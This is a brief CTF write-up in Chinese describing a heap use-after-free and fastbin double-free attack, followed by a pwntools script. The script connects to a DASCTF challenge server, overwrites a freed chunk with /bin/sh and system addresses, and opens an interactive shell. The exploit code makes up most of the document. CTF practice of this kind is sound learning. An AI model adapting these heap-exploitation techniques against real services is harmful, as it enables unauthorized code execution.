


1. **创建3个chunk** (0x80大小)
   
2. **双重释放** → 先释放chunk1，再释放chunk0，形成fastbin循环链表
   
3. **UAF利用** → 重新分配0x10大小的chunk，但此时malloc返回的是之前释放的chunk
   
4. **覆盖关键数据** → 在释放的chunk中写入 `/bin/sh` 地址和 `system` 地址
   
5. **触发调用** → 通过show或delete触发执行

# UAF&exp


```python
from pwn import *

# p=remote("node3.buuoj.cn",26770)
p=remote("28f56ef897122001e8b1bded.tcp-ctf2.dasctf.com", 9999, ssl=True)
elf=ELF('./d')
context.log_level="debug"

def add(size,content):
	p.recvuntil("Your choice: ")
	p.sendline("1")
	p.recvuntil("Please input size: ")
	p.sendline(str(size))
	p.recvuntil("Please input content: ")
	p.send(content)

def delete(index):
	p.recvuntil("Your choice: ")
	p.sendline("2")
	p.recvuntil("Please input list index: ")
	p.sendline(str(index))

def show(index):
	p.recvuntil("Your choice: ")
	p.sendline("3")
	p.recvuntil("Please input list index: ")
	p.sendline(str(index))

bin_sh=0x602010
system=elf.plt['system']
print(hex(system))

add(0x80,"aaaa")
add(0x80,"bbbb")
add(0x80,"cccc")

delete(1)
delete(0)

add(0x10,p64(0x602010) + p64(system))

show(1)
p.interactive()	

```